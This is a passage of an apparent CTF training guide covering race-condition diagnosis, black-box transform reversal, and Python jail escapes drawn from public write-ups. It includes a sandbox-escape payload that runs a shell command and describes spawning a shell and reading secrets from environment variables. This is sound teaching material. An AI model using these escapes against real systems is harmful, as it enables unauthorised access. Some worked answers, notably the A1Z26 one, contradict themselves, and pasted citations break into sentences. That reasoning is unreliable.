> > The reset gives every run the same starting point, so differences are attributable to timing and not to leftover history. Repeated trials stop being about averaging noise out of a latency number; here the *distribution of outcomes* (6, 6, 5, 6, 3) is itself the signal, because the spread is the evidence of interleaving.

### Retention Anchors

- **Primitive:** race condition = outcome depends on *interleaving* of overlapping operations; it lives in a check-then-act gap.
- **Causal edge:** reset + sequential first → identical and unremarkable → overlap → outcome differs from sequential and varies between trials → race.
- **Causal edge:** sequential transcript reproduces the oddity itself, identically each time → hidden state; overlap adds nothing if operations are atomic.
- **Causal edge:** sequential runs already differ from each other → not a race and not state; it is non-determinism.
- **Refuted:** "any inconsistency is a race" (random server varied with no overlap). "Races only in binary exploitation" (CVE-2016-5195 is kernel level, CVE-2018-15664 is a path check-then-use in a container tool, and the same shape fits plain web coupons).
- **Time rule:** about 20 minutes; stop and re-triage if sequential runs disagree, or if dozens of overlapped trials never differ from sequential.

## Chapter 3 Synthesis: State and Timing as Hypothesis Classes

### Cross-Unit Mental Model Map

```mermaid
flowchart TD
    A["Behavior looks inconsistent across attempts"] --> B{"Sequential replay: same input, repeated, no overlap, no reset"}

    B -->|"Runs already differ from each other"| C["Non-determinism / Randomness"]
    B -->|"Runs identical and unremarkable"| L["Baseline confirmed reproducible"]

    L --> D{"Content byte-identical — does timing vary with partial correctness?"}
    D -->|"Signal persists vs known-wrong baseline, across repeats"| E["Timing Side-Channel"]
    D -->|"Candidates cluster within jitter, no outlier"| I["Stop-and-re-triage: widen trials or abandon timing"]

    L --> F{"Apply state-reset test: wipe or withhold suspected storage"}
    F -->|"Behavior changes or reverts after reset"| G["Persistent Hidden State"]
    F -->|"Reset changes nothing"| H["Re-triage: deterministic function of input alone"]

    L --> J{"Re-run same operation but overlapped / concurrent"}
    J -->|"Differs from sequential AND varies trial to trial"| K["Race Condition: check-then-act gap"]
    J -->|"Overlap adds nothing, operations atomic"| H

    G -.->|"a counter/threshold can itself be read-then-written non-atomically"| K
    C -.->|"don't mistake for"| K
```

### Side-by-Side Discrimination Table

| Concept | Core Test | Confirming Signal | Easily Confused With | Failure Mode to Avoid |
| --- | --- | --- | --- | --- |
| **Persistent Hidden State** | State-reset test: wipe/withhold the suspected storage, repeat the *same* input | Sequential replay alone already reproduces the oddity identically; output changes or reverts only once the storage is actually cleared | Randomness (a monotonically incrementing counter "looks" random) | Assuming "it changes every call" means random, instead of checking whether it changes by a fixed, state-dependent rule |
| **Non-determinism / Randomness** | Sequential replay of the identical input, multiple times, **no overlap, no reset** | Runs differ from each other even with nothing concurrent and nothing reset | Race condition (both show run-to-run variance) | Calling any inconsistency a "race" before confirming sequential runs are even consistent in the first place |
| **Timing Side-Channel** | Clustered repeated trials per candidate, compared against a known-wrong baseline — judge timing, not content | Byte-identical replies, but a timing delta that survives repetition and re-baselining as the known prefix grows | A single slow response (anecdote, not evidence); also wrongly assumed crypto-only | Treating keyspace size as the only cost metric, or accepting one slow sample as confirmation |
| **Race Condition** | Reset + run sequentially first (must be unremarkable) → then force overlap of the same operation | Overlap produces an outcome that differs from the sequential run **and** varies between trials; sequential alone never reproduces it | Hidden state (if sequential alone reproduces the oddity, overlap is irrelevant); also wrongly assumed binary-exploitation-only | Skipping the sequential baseline and jumping straight to "it's a race" the first time two trials disagree |

### Interleaved Practice Set

> [!question] 1. A login endpoint locks the account after exactly 3 failed attempts, every time you test it one request at a time. Deleting the session's attempt-counter file resets the count to 0. But when you fire 6 failed attempts in parallel, the lockout sometimes doesn't trigger until attempt 5 or 6, and the overshoot amount varies between runs. What's actually going on, and what two things did you just confirm?
>
> [!check]- Answer & Why  
> You confirmed **two separate facts that combine**: (1) the attempt count is **persistent hidden state** — the reset test (deleting the counter file) proves it, and sequential replay alone reproduces the lockout identically every time; (2) the lockout logic itself has a **race condition** — "read count → compare to 3 → increment and save" is a check-then-act gap, so overlapping requests can all read the same pre-increment value before any of them writes back, letting more than 3 through. This is exactly the dotted relationship in the mental model: a counter being persistent state doesn't make its *update* atomic. Don't stop at "it's state" just because a reset test succeeded — the overshoot only appears under overlap, which is the race signature, not the state signature.

> [!question] 2. A password-check oracle returns a byte-identical "wrong password" message for every incorrect guess. You notice response time creeping upward over the course of your session — attempt #50 is consistently slower than attempt #5, regardless of what you guess. Is this your timing side-channel?
>
> [!check]- Answer & Why  
> Not yet — this is a **confound, not a signal**, and it's a trap that straddles two units. A real timing side-channel's delay should correlate with *how correct the guessed prefix is*, re-baselined as that prefix grows. Here the delay correlates with *attempt count regardless of guess content* — that smells like **persistent hidden state** (e.g., every attempt is appended to a growing log file that's rescanned or rewritten each time, so I/O cost scales with history length). Before trusting any timing measurement, run the state-reset test: clear whatever might be accumulating (cookie, session, log) and see if attempt #5-after-reset is fast again even though you're "further into" your overall guessing. If timing resets with state, you were measuring state-driven latency, not a character-level side-channel — go re-baseline against *candidate correctness*, not *attempt number*, before concluding anything.

> [!question] 3. A coupon code returns "redeemed" on first use and "already used" on every subsequent sequential attempt — completely consistent across dozens of manual retries. When you fire the same code from two separate sessions at the exact same instant, both occasionally report success, and the double-success rate varies between trials. Race condition, hidden state bug, or randomness?
>
> [!check]- Answer & Why  
> **Race condition**, not a state bug and not randomness. Run it through the decision tree: sequential replay is identical and unremarkable (rules out randomness, and rules out "the state check is simply broken" — state does correctly block round 2 when there's no overlap). The anomaly appears *only* under overlap and *varies* between overlapped trials — that's the textbook race signature: check ("is this code used?") and act ("mark it used") are separated by a gap two concurrent requests can both land in. This is the same shape as CVE-2018-15664's check-then-use gap, just in a web coupon instead of a container tool — confirming that races aren't a binary-exploitation-only phenomenon.

> [!question] 4. You suspect a timing side-channel on a 4-character PIN prompt. You've run 40 trials per candidate digit at position 1, and the timings all land within a tight band with no digit standing out as an outlier. What do you do next?
>
> [!check]- Answer & Why  
> This is the **stop-and-re-triage signal**, not a reason to keep squinting at the same 40 trials. Candidates clustering inside your jitter floor with no clear outlier after a reasonable trial count means either (a) the experiment needs to be widened — more trials, better baseline isolation, controlling for network/system jitter — or (b) the timing hypothesis should be abandoned in favor of another hypothesis class from this chapter (hidden state affecting latency, as in problem 2, or plain non-determinism in server load). The discipline from this unit is explicit: one measurement is an anecdote, and so, eventually, is a stalled cluster of measurements — don't mistake persistence for progress.

### Novel Transfer Challenge

> [!question] A Misc challenge exposes a leaderboard: `POST /submit {score}` appends your score to a stored list and returns your rank. Testing alone, sequential submissions are completely consistent — same score always yields the same rank, and clearing your session cookie resets your rank history to empty. You also notice rank-calculation time grows noticeably the more scores you've personally submitted in a session. Out of curiosity you script 10 teammates submitting simultaneously at the same instant: occasionally two submissions land at the *same* rank number, and which two collide changes from run to run. You initially suspect this must be a timing side-channel because response times are clearly not constant. Walk through what's actually happening and why your first instinct is wrong.
>
> [!check]- Answer & Why  
> This scenario bundles all three units, including the same timing-confound trap from practice problem 2. Step through the tree:
>
> 1. **Rule out pure randomness first:** sequential submissions alone are perfectly consistent — same input, same rank, every time. That kills "it's just random."
> 2. **Confirm hidden state, correctly scoped:** clearing the cookie resets history, so your score list is **persistent hidden state** — confirmed properly via the state-reset test, not assumed from "numbers keep changing."
> 3. **Diagnose the timing observation as a confound, not a side-channel:** the growing response time correlates with *how many scores you've personally submitted* (list length), not with *how close a guessed value is to anything secret*. There's no "correctness" being guessed here at all — a side-channel requires timing to leak information about an unknown you're trying to recover. This is just an $O(n)$ or $O(n\log n)$ operation (inserting into / re-sorting a growing list) getting slower as the persistent state grows. Treating "timing is not constant" as sufficient evidence for a side-channel is the same error as problem 2 and the chapter's explicit error trap about re-baselining — here the right move is to recognize there's no baseline-vs-candidate structure at all, so the side-channel hypothesis doesn't even apply.
> 4. **Diagnose the collision as a race, using the sequential-first rule:** sequential submissions never collide in rank — only concurrent submissions do, and the specific colliding pair varies between runs. That is the race signature from Unit 3: "read current rank list → compute my rank → append" is a check-then-act gap, and ten simultaneous writers can read the same pre-append list before any of them commits, producing duplicate ranks that differ run to run.
>
> **Net diagnosis:** persistent hidden state (the score list, correctly confirmed) + a race condition in its unsynchronized read-compute-append sequence (correctly confirmed via sequential-vs-overlap) + an irrelevant timing observation that is a state-driven confound, not a side-channel (correctly rejected because it has no correctness-correlated signal to test against a baseline). The challenge is "novel" only in dressing — the underlying diagnostic moves are exactly the reset test, the sequential-vs-overlap test, and the discipline of asking "does this timing variation correlate with something secret, or just with state size?" from the three units above.


# Semantic Transforms and the Jail Synthesis

## Semantic Transform Challenges: Reverse-Engineering a Black-Box Function

## Semantic Transform Challenges: Reverse-Engineering a Black-Box Function

### Advance Organizer

**Goal.** You are given a function you can call but cannot read. You feed it inputs, see outputs, and must work out the rule it applies. You will do this by designing a few inputs that differ in exactly one place and reading what changed in the output, instead of guessing a rule from one example.

**Terms used in this unit.**

- **Black box:** something you can run but not open. You see what goes in and what comes out, nothing else.
- **Semantic transform:** a function that changes the *meaning-carrying structure* of data (which character goes where, how characters are paired, what gets counted) rather than just re-spelling it in another alphabet. Base64 re-spells. A transform that merges two characters into one is a semantic transform.
- **Minimal pair:** two inputs that differ in exactly one position. If the outputs differ, that one position is responsible for the difference.
- **Code point:** the number a character is stored as. `a` is 97 (hex `0x61`). Python's `ord()` shows it and `chr()` reverses it.

**Prerequisites, one line each.**

- *Three behavioral dimensions (ch01.it03):* a mystery challenge can vary in state, timing, or semantics, and each leaves a different signature.
- *Differential analysis (ch02.it03):* you learn an unknown format by comparing it against a known-good sample, changing one thing at a time.

**When this applies.** The challenge is a service, script, or function that answers your input, the answer is clearly *related* to your input, and no category label fits. Typical opening symptom: you type `ab`, get one odd character back, and nothing in your tool kit names it.

**Realistic novice timebox for this procedure:** 20 minutes from first probe to a confirmed rule. **Stop and go back to the artifact checklist if** you have run 10 probes and cannot say what one input position controls, or if the same input gives different outputs (that points at state or timing, not semantics, so you are on the wrong dimension).

---

### Entry Prediction

> [!question] Entry Prediction  
> A black box takes the string `ab` and returns a single character, `慢`. A teammate says, "Looks like encoding. Throw it at base64 and see." Before reading on, predict: (1) what does base64 do to a 2-character input, and why does that already contradict the output you see? (2) If you wanted to learn the rule, what *second* input would you send first, and why that one?
>
> > [!check]- Answer & Why  
> > (1) Base64 turns 3 input bytes into 4 ASCII characters, and pads the tail with `=`. For `ab` it produces `YWI=`, four ASCII characters, so the output *grows*. The box returned *one* character, so the output *shrank*. A re-spelling tool cannot make two characters into one. That is evidence against "encoding" before you have run a single tool.  
> > (2) Send `aa` or `ac`, a **minimal pair** with `ab` that changes only the second character. One changed position means any change in the output is attributable to that position. Sending a totally different input like `hello` changes many things at once and teaches you almost nothing about which one mattered.

---

### Conceptual Why + Worked Example

#### Why the procedure works

A single input/output pair is consistent with *many* rules. `ab → 慢` could be a lookup table, a hash, a pairing of characters, a sum, or a random pick. Each additional **minimal pair** removes whole families of rules, because every rule family makes a different prediction about what changes when one position changes. This is the same logic as differential analysis against a known-good sample (ch02.it03), except the "known-good sample" is the box's answer to your own previous input.

The procedure has four moves:

1. **Baseline:** call the box twice with the same input. If answers differ, stop; this is not a pure semantic transform (see Boundary Conditions).
2. **Vary position 1 only**, then **position 2 only**, and record what moves.
3. **Vary length** (shorter, longer, odd, even) to find the unit the box works in.
4. **Write the rule, predict a new output, and test the prediction.** A rule you have not used to predict something you have not seen is still a guess.

```mermaid
flowchart TD
    A[Baseline: same input twice] -->|outputs equal| B[Vary position 1 only]
    A -->|outputs differ| X[Wrong dimension: check state / timing]
    B --> C[Vary position 2 only]
    C --> D[Vary length: odd, even, longer]
    D --> E[Write rule as a formula]
    E --> F[Predict an unseen input]
    F -->|prediction matches| G[Rule confirmed]
    F -->|prediction fails| H[Hypothesis killed: revise rule, keep probe log]
```

#### Worked example: picoCTF 2021 "Transformation"

**Real artifact.** picoCTF 2021, challenge **"Transformation"** (retired, publicly archived in picoCTF's challenge archive). The challenge ships a file `enc` containing a short string of non-Latin characters and a one-line description of the encoder that produced it. `[Unverified]` I am reproducing the encoder from the challenge description from memory and cannot check it against the archive from this environment; before you rely on this unit, download the challenge from the archive and diff the one-liner against the `f` function below. This unit does **not** reproduce the challenge's `enc` contents or its flag. Fetch them yourself from the archive; the point here is the method.

**How we turn it into a black box.** The real challenge hands you the encoder. For practice, we put the function in a file and agree not to read it while probing, only to call it. At the end we open the file and check our inferred rule. That check is the part you do not get on a true black-box challenge, which is why step 4 above (predict, then test) matters.

**Environment and exact commands.**

- Base: the commands below were **observed on Ubuntu 24.04.5 LTS with Python 3.12.3** (the authoring sandbox). They use only the Python standard library and the `base64` tool from coreutils, both present on Debian and Kali, but I did not run them on Kali itself. **Re-run on your Kali lab and compare.**
- No extra packages are needed. No licensed tool or hardware is involved.

Setup (the black box, saved as `oracle.py`; do not read it until step 5):

```bash
cat > oracle.py << 'EOF'
import sys
def f(flag):
    return ''.join([chr((ord(flag[i]) << 8) + ord(flag[i + 1])) for i in range(0, len(flag), 2)])
if __name__ == "__main__":
    print(f(sys.argv[1]))
EOF
```

**Step 1. Baseline (is it deterministic?).**

```bash
python3 oracle.py "ab"; python3 oracle.py "ab"
```

Observed:

```
慢
慢
```

*Rationale:* same input, same output. That rules out a random component, hidden state that changes between calls, and a timing-dependent answer for this input. We are on the semantics dimension and can proceed. (One agreeing pair is not proof of no state, but it is enough to proceed; if later probes disagree with each other, come back here.)

**Step 2. Minimal pairs, varying one position at a time.**

```bash
for s in aa ab ba bb ac ad; do printf '%s -> ' "$s"; python3 oracle.py "$s"; done
```

Observed:

```
aa -> 慡
ab -> 慢
ba -> 扡
bb -> 扢
ac -> 慣
ad -> 慤
```

*Reading the deltas:*

- `aa → ab → ac → ad` changes only the **second** input character, and the output moves to a *neighboring* character each time (慡, 慢, 慣, 慤). Consecutive input letters give consecutive output characters. That is **order-preserving and local**, not a hash (a hash would scatter them) and not a random lookup.
- `aa → ba` changes only the **first** input character, and the output jumps to a *different* character (慡 → 扡). So the first character matters too, and it moves the output by a larger step than the second does.
- `ab → bb` (first position varied, second held at `b`) gives 慢 → 扢, a large jump again, and `ba → bb` (second position varied) gives 扡 → 扢, a small step again. Position 1 is "big steps," position 2 is "small steps."

*Why this is information gain:* "big step" vs "small step" is exactly what you see when a number is built from two digits, the first in a higher place than the second. That one observation eliminated hashes, per-character substitution (which would give *two* output characters), and random lookups.

**Step 3. Read the numbers instead of the glyphs.**

Looking at glyphs is useless here; we need code points.

```bash
python3 - << 'EOF'
from oracle import f
for s in ["aa","ab","ba","ac","bb"]:
    o=f(s); print(s, "->", o, "U+%04X"%ord(o), "bytes(in)=%s"%s.encode().hex())
EOF
```

Observed:

```
aa -> 慡 U+6161 bytes(in)=6161
ab -> 慢 U+6162 bytes(in)=6162
ba -> 扡 U+6261 bytes(in)=6261
ac -> 慣 U+6163 bytes(in)=6163
bb -> 扢 U+6262 bytes(in)=6262
```

*Rationale:* the output code point is `U+6162` when the input bytes are `61 62`. The output number is literally the two input bytes **written side by side**. The first byte lands in the high half (`0x61xx`), the second in the low half (`0xxx62`). This explains Step 2 exactly: raising the first byte by 1 moves the output by 256, raising the second by 1 moves it by 1.

**Step 4. Vary length to find the working unit.**

```bash
for s in a abcd abcdef; do printf '%s (len %s) -> ' "$s" "${#s}"; python3 oracle.py "$s" 2>&1 | tail -1; done
```

Observed:

```
a (len 1) -> IndexError: string index out of range
abcd (len 4) -> 慢捤
abcdef (len 6) -> 慢捤敦
```

*Rationale:* even lengths work and output length is half of input length (4 in, 2 out; 6 in, 3 out). Odd length *crashes*. A crash is evidence, not an obstacle: the function reads characters in **pairs** and reaches past the end when a pair is incomplete. This also tells you how to build any test input for the real challenge: it is an even-length text.

**Step 5. Write the rule, predict, test, then open the box.**

Rule (stated as a formula): for each consecutive pair $(c_1, c_2)$ of input characters, output the single character with code point

$$
\text{out} = 256 \cdot \text{ord}(c_1) + \text{ord}(c_2)
$$

Prediction on an input we have not sent: `hello!` is `68 65 | 6c 6c | 6f 21`, so the output code points should be `U+6865`, `U+6C6C`, `U+6F21`. Test by running the inverse of the rule (split each output code point back into high and low byte):

```bash
python3 - << 'EOF'
from oracle import f
def inv(t): return ''.join(chr(ord(c)>>8)+chr(ord(c)&0xFF) for c in t)
o=f("hello!"); print("hello! ->", o, "-> inverse:", inv(o))
EOF
```

Observed:

```
hello! -> 桥汬漡 -> inverse: hello!
```

*Rationale:* the inverse recovered the original, which confirms the rule on an input we never used to build it. Only now is it safe to `cat oracle.py` and compare: the code shifts the first character left by 8 bits (that is the $256\times$) and adds the second. On the real challenge, applying `inv` to the contents of `enc` is the whole solve.

**Alternatives we rejected, and the evidence for each.**

| Hypothesis | Prediction | What killed it |
| --- | --- | --- |
| Encoding (base64 and friends) | ASCII output, longer than input | Output is 1 non-ASCII character for 2 inputs (Entry Prediction; `YWI=` is 4 ASCII characters) |
| Per-character substitution | Changing position 2 changes *only* a second output character | There is only one output character, and it moves with *both* positions |
| Hash or randomizing function | Neighbor inputs give scattered outputs | `aa, ab, ac, ad` give adjacent characters |
| Nondeterministic or stateful | Repeat call differs | Step 1 gave identical output |

---

### The Failed Path (the misconception this unit corrects)

**Wrong hypothesis: "It's encoding, so reach for base64 and friends first."** The reasoning feels natural because the output *looks* like gibberish. What kills it is a property you can read off the artifact in seconds: **output length and character set**. Base64 and hex expand the data and stay in ASCII; this box *shrinks* it and leaves ASCII entirely. Run one comparison to see it:

```bash
printf 'ab' | base64; printf 'abcd' | base64
```

Observed:

```
YWI=
YWJjZA==
```

Two input bytes became four output characters, and four became eight. The transform under study goes the opposite direction.

**Second misconception: "One example is enough to infer the rule."** From `ab → 慢` alone you cannot distinguish pairing, lookup, hashing, or sum. Step 2 showed it took six inputs, each differing from another by one position, to separate them.

---

### Faded Example

Now you do part of it. The box below is a *different* function (not from the example above), run in the same lab. Probe results are given as a log; fill in the missing steps.

```bash
for s in aaaa aaab aaba abaa baaa; do printf '%s -> ' "$s"; python3 mystery.py "$s"; done
```

Observed log (given):

```
aaaa -> 4
aaab -> 4
aaba -> 4
abaa -> 4
baaa -> 4
```

```bash
for s in a ab abc; do printf '%s -> ' "$s"; python3 mystery.py "$s"; done
```

Observed log (given):

```
a -> 1
ab -> 2
abc -> 3
```

> [!question] Faded Step 1 (done for you, then you continue)  
> *Done for you:* The first batch changes one position at a time, and the output never changes. The second batch changes length, and the output tracks length exactly.
>
> **Your turn.** (a) Which single hypothesis about the rule do both logs support? (b) Name one input that would **distinguish** your hypothesis from a competing one, "output is the number of distinct characters," and say what each hypothesis predicts for it. (c) Is a single new probe enough to *confirm* your rule?
>
> > [!check]- Answer & Why  
> > (a) The output is the **length** of the input: it ignores which characters are in each position (first batch) and counts up one per character (second batch).  
> > (b) Use `aaaa`. The "length" hypothesis predicts `4`; the "distinct characters" hypothesis predicts `1`. The log already contains `aaaa -> 4`, which kills "distinct characters". The earlier probes `aaab` and `abaa` could not separate them from each other by themselves, because with 2 distinct letters the "distinct" count would be 2, not 4, so those also kill it; the reading to take away is that you want an input where the two hypotheses *disagree*, which is exactly what makes a probe informative.  
> > (c) No. One probe can kill a hypothesis but cannot confirm one. Confirmation is a prediction on a **fresh** input (say `xyzzy`, predicted `5`), including an edge case such as an empty string, since a length rule and, for example, "count of non-space characters" disagree on `a b`.

---

### Boundary Conditions & Failure Modes

- **The box is not a pure function.** If Step 1 gives different outputs for the same input, minimal pairs stop working, because a difference could come from your edit *or* from the box changing underneath you. Go back to the three behavioral dimensions (ch01.it03): repeat the identical input many times and look for a pattern in output or latency (state, timing) before probing semantics.
- **The input space is too narrow to vary one position.** Some boxes only accept words from a list or fixed-length numbers. Vary within the allowed set and note the restriction as evidence: a restricted alphabet is itself a fingerprint.
- **Your minimal pair changed two things.** Changing `ab` to `ba` swaps *both* positions. It is a legal probe but a poor one, because you cannot say which swap caused the delta. Prefer `ab → aa` or `ab → bb`.
- **Output looks like gibberish but is not meaningless.** Glyphs mislead (慢 vs 慡 look unrelated). Always convert outputs to numbers (`ord`, hex) before concluding there is no pattern.
- **The rule is stated but never tested.** A rule that has not predicted an unseen output is still a hypothesis.
- **Stop and go back to the artifact checklist if** 10 probes pass with no position-to-output relationship, or the box rejects most inputs (you may be talking to a validator, not a transform).

---

### Exit Check (Unassisted Problem & Transfer)

> [!question] Exit Problem  
> A box returns these results (all observed, same function, run twice each with identical results):
>
> 
>
```
a   -> b
b   -> c
z   -> a
ab  -> bc
za  -> ab
```
>
> (1) State the rule as precisely as you can. (2) Which *one* probe would you send next to check the wrap-around behavior, and what does your rule predict? (3) Name the hypothesis from this unit's table that a single pair like `a -> b` cannot rule out.
>
> > [!check]- Answer & Why  
> > (1) Each character is replaced by the next one in the alphabet, and `z` wraps to `a` (a Caesar-style shift of 1, applied per character with no interaction between positions: `za → ab` shows each position transforms independently of its neighbor).  
> > (2) Send `Z` or `zz`. If the rule is lowercase-only wrap, `zz` should give `aa`; sending uppercase `Z` tests whether case is preserved or shifted differently, which is a path your logs do not cover. Pick the probe where your rule and the plausible competitor disagree.  
> > (3) "Next character by code point" (`ord(c)+1`) would also give `a -> b` and `ab -> bc`. Only `z -> a` kills it, since code-point `+1` would give `{`. This is why the wrap-around probe is the discriminating one.

> [!question] Transfer Problem  
> A challenge service accepts any lowercase word and returns a string of digits. You send `a`, `b`, `c` and get `1`, `2`, `3`. You send `ab` and get `12`. A teammate declares "it's A1Z26, done." Describe two minimal pairs that could *refute* them, and say what each result would mean.
>
> > [!check]- Answer & Why  
> > Send `j` and `ab`-style joins such as `aj`. Under A1Z26 with simple concatenation, `j` gives `10` and `aj` gives `110`, which is ambiguous with `k` followed by `a`? No: `k` is `11`, so `11` + `0`... which shows the real issue: plain concatenation makes `aj` (`1`,`10`) and `ka` (`11`,`1`) collide as `110` vs `111`, so test `aj` and `ka` directly. If the box separates them (a delimiter, fixed width like `0110`), the teammate's rule is incomplete and the *separator* is a hidden part of the format; if it returns colliding strings, the teammate is right but the output is not uniquely reversible, which matters for how you would decode a captured value. The lesson: your first three probes confirmed the easy cases; the informative probes are the ones where two plausible rules *disagree*.

---

### Retention Anchors

**Decision triggers**

- Output is *shorter* than input and not ASCII → suspect a semantic transform (pairing, packing, counting), not an encoding.
- A one-position change moves the output by a *large* step in one position and a *small* step in another → positions carry different weights, so look for a number built from digits or bytes.
- Same input, different outputs → leave this unit's procedure; you are on state or timing.

**Invariants**

- Minimal pairs change exactly one thing. If you changed two, you do not know which one mattered.
- A rule is only real after it predicts an input you have not sent.
- Convert glyphs to numbers before deciding something has no pattern.

**Common error traps**

- Running base64 or hex tools on output that is *shorter* than the input.
- Treating a crash on an odd-length input as a dead end; it tells you the working unit.
- Declaring victory from the easy cases (`a`, `b`, `c`) and never probing the edge where two candidate rules diverge.

## Sandbox and Jail Escapes as a Misc Hypothesis, Not a Destination

## Sandbox and Jail Escapes as a Misc Hypothesis, Not a Destination

### Advance Organizer

**Goal.** Given a misc challenge that presents some kind of interactive restricted prompt — an `nc` connection to a REPL, an upload box that "runs your code," a shell that filters what you type — generate a short, ranked set of structural hypotheses for what the artifact actually *is*, run the cheapest experiment that tells two of those hypotheses apart, and resolve the challenge with no more than two wrong guesses along the way.

**Refresher on what you already have.**

- From **ch00.it02 (Jail Primitive Recall)**: you can already re-derive chroot (restricts the filesystem root a process sees), seccomp-bpf (restricts which syscalls a process may make), and restricted-Python builtins (strips dangerous names out of the `eval`/`exec` namespace) from a concrete escape, on demand.
- From **ch04.it01 (Semantic Transform)**: you already treat an unlabeled black-box function as something to be probed with input/output pairs and minimal-pair design, rather than guessed at from its apparent purpose.

**When this applies.** The moment a misc artifact hands you something that *looks* like a jail — a prompt, a title containing "jail" or "sandbox," a server that echoes back restricted output — and your hand starts moving toward a bypass you memorized in CTF06/CTF08 before you've confirmed that *this instance* has the boundary shape you think it has.

---

> [!question] Entry Prediction  
> You connect to a retired misc challenge titled **Pyjail**, described only as "Escape me plz," running a restricted Python `exec` loop over a banned-word filter.The task gave a Pyjail challenge where players could execute Python commands, but very restricted input, where banned words caused failure and builtins were inaccessible. You immediately send your memorized CTF06 payload: `__import__('os').system('cat flag.txt')`.  
> [ctftime](https://ctftime.org/writeup/25925)  
> Predict: does this work? If not, what specifically kills it, and what does that tell you about how to proceed?

> [!check]- Answer & Why  
> It fails on two counts at once, and that's the useful part. First, `__builtins__` is not bound as a name you can reference directly in this exec'd scope — the jail restricted access to Python's built-in functions, so `__import__` isn't reachable by typing its name. Second, even if it were, "import" and "os" are exactly the kind of tokens a banned-word filter is built to catch.  
> [ctftime](https://ctftime.org/writeup/25925)  
> The payload failing does **not** mean the jail hypothesis is wrong — it almost certainly *is* a restricted-exec jail. What it means is that you recalled a *generic* bypass without first checking what *this* jail's filter actually blocks and what it still exposes. Printing the bare name `globals` returned the full globals dictionary as a response — that single cheap probe, not a memorized payload, is what should have come first. This is the misconception to retire: **seeing a restricted-shell prompt does not mean the solve path is a known jail-break technique from CTF06/08.** It means "jail" is your leading hypothesis, still unconfirmed in its specifics. [ctftime](https://ctftime.org/writeup/25925)

---

### Conceptual Why + Worked Example

**New concept — jail-as-one-hypothesis reframing.** When an artifact shows you an interactive restricted prompt, "this is a sandbox/jail requiring an execution-boundary bypass" is exactly one entry in your hypothesis set, competing against: this is a semantic-transform puzzle wearing a shell costume, this is a state-dependence puzzle (the "prompt" just reflects hidden server state), or this is RE with extra steps (the real win condition lives in the program's own source, reachable only after you decompile it). The title and the surface behavior bias you toward the jail hypothesis; they don't confirm it.

**New concept — boundary-probe-before-bypass discipline.** Before spending effort recalling *which* bypass technique applies, run one cheap, low-risk probe that reveals the actual boundary shape of *this* instance: what's banned, what identifiers survive, how long an input can be, whether output comes back at all. Two jails with the same title can have completely different filters — the probe is what tells you which bypass family is even on the table.

**Worked example — a retired jail where "got a shell" was not "solved."**

The challenge, publicly documented as *hell_of_a_jail*, opens with a prompt stating you must call `exit()` with an argument to escape.The challenge put players in a Python jail that told them they needed to call exit() with a parameter to escape it. That framing already does half your hypothesis work: the win condition is a *specific function call*, not "run any shell command," so RE-on-the-checker is already a live second hypothesis even before you've typed anything. [ctftime](https://ctftime.org/writeup/15194)

Boundary probe, run cheaply (a handful of short test inputs, a few seconds each) before any bypass attempt:testing revealed that commands longer than 12 characters were truncated, periods were filtered out, double underscores were filtered out but single underscores were not, double quotes could not be used, and almost no functions worked because imports were blocked entirely. [ctftime](https://ctftime.org/writeup/15194)

| Probe sent | What it reveals |
| --- | --- |
| Input > 12 chars | Truncation — payload must be short |
| `.` in input | Attribute-access syntax is filtered |
| `__x__`-style name | Dunder filtering present, but single `_` survives |
| `"` in input | String literals need single quotes only |
| `import x` | Blocked outright — need a non-`import` path to modules |

The resolve used a bug in how the `.` and `__` filters were applied relative to each other— the underscore and period filtering were applied in the wrong order, which the writeup reports as the opening that let a short alias be constructed despite the length and dunder limits. Treat that as **a class of thing worth testing for** (two independent filters, applied in sequence, can leave a gap where one filter's output re-creates a pattern the other filter already finished checking) rather than a specific string to memorize — the exact substitution isn't preserved in the public account, and reconstructing it from memory would violate the "never invent a payload" rule this unit runs under. `[Unverified: exact substitution string]` [ctftime](https://ctftime.org/writeup/15194)

Once the short alias existed, the shell step was anticlimactic:calling the constructed alias with the argument 'sh' produced a working shell. **This is the pivot point the unit is named for.** A shell is execution, not resolution — the challenge's actual win condition was never "get a shell," it was "call `exit()` correctly," and nobody yet knew what "correctly" meant. That required dropping the jail hypothesis and picking up the RE hypothesis on the *jail program itself*: [ctftime](https://ctftime.org/writeup/15194)

```bash
# Debian 12 (bookworm), Python 3.11
# uncompyle6 only supports bytecode up to ~3.8; for newer targets use the
# actively maintained fork instead (free equivalent, labeled):
python3 -m pip install decompyle3==3.9.2
decompyle3 jail.pyc > jail_source.py
```

Reading the recovered source showed the actual check inside `exit()`:the decompiled exit() function checked its argument against a key read from an environment variable, which — since a shell was already in hand — could simply be read with env to produce the flag. [ctftime](https://ctftime.org/writeup/15194)

```mermaid
flowchart TD
  A["Prompt: must call exit(arg) to escape"] --> B["Hypothesis: jail / restricted-exec"]
  B --> C["Cheap probe: send short test strings"]
  C --> D["Boundary found: 12-char limit, '.' filtered,
'__' filtered but '_' ok, no quotes, no import"]
  D --> E["Exploit filter-order gap -> build short alias"]
  E --> F["Shell via alias('sh')"]
  F --> G{"Is the challenge solved?"}
  G -- "No: exit() check is still unknown" --> H["Pivot hypothesis: RE on jail.pyc"]
  H --> I["decompyle3 jail.pyc"]
  I --> J["Recovered check: exit(arg) compares arg
to os.environ key"]
  J --> K["env | shell already open -> flag"]
```

Two hypotheses, one challenge, one pivot — and exactly the pivot a learner who treats "jail" as the destination never makes.

---

### Faded Example

A different retired misc challenge, *Python Shell*, hands you an upload box instead of a live REPL: upload a `.py` file, it runs server-side, stdout comes back, butthe server said it may refuse to run the file if it detects dangerous strings, and enforced a byte limit and a timeout. Here's a partial solve; one step is missing — fill it in. [ctftime](https://ctftime.org/writeup/26593)

1. Open a half-closed TCP connection so you can send a file and then read output without closing the write side prematurely:

   

   ```bash
   # Debian 12, socat 1.7.4.4
   socat -t1 - TCP:misc.utctf.live:4353
   ```
2. Confirm the channel works with an inert payload: `print('xxx')` returns `xxx`.A simple print('xxx') payload returned xxx, confirming the channel worked. This is your known-good baseline. [ctftime](https://ctftime.org/writeup/26593)
3. **[missing step]** You have a "dangerous string" filter mentioned in the brief, but you don't yet know *where* it runs: on the raw text you upload, or on something deeper (parsed AST, compiled bytecode). What's the one cheap experiment that discriminates between those two, before you build any real payload?
4. (Given the filter's actual layer) Construct the win payload accordingly, respecting the byte limit and 2-second timeout.
5. Observed flag: `utflag{unclean_input}`.The retrieved flag was utflag{unclean_input}. [ctftime](https://ctftime.org/writeup/26593)

> [!check]- Answer & Why  
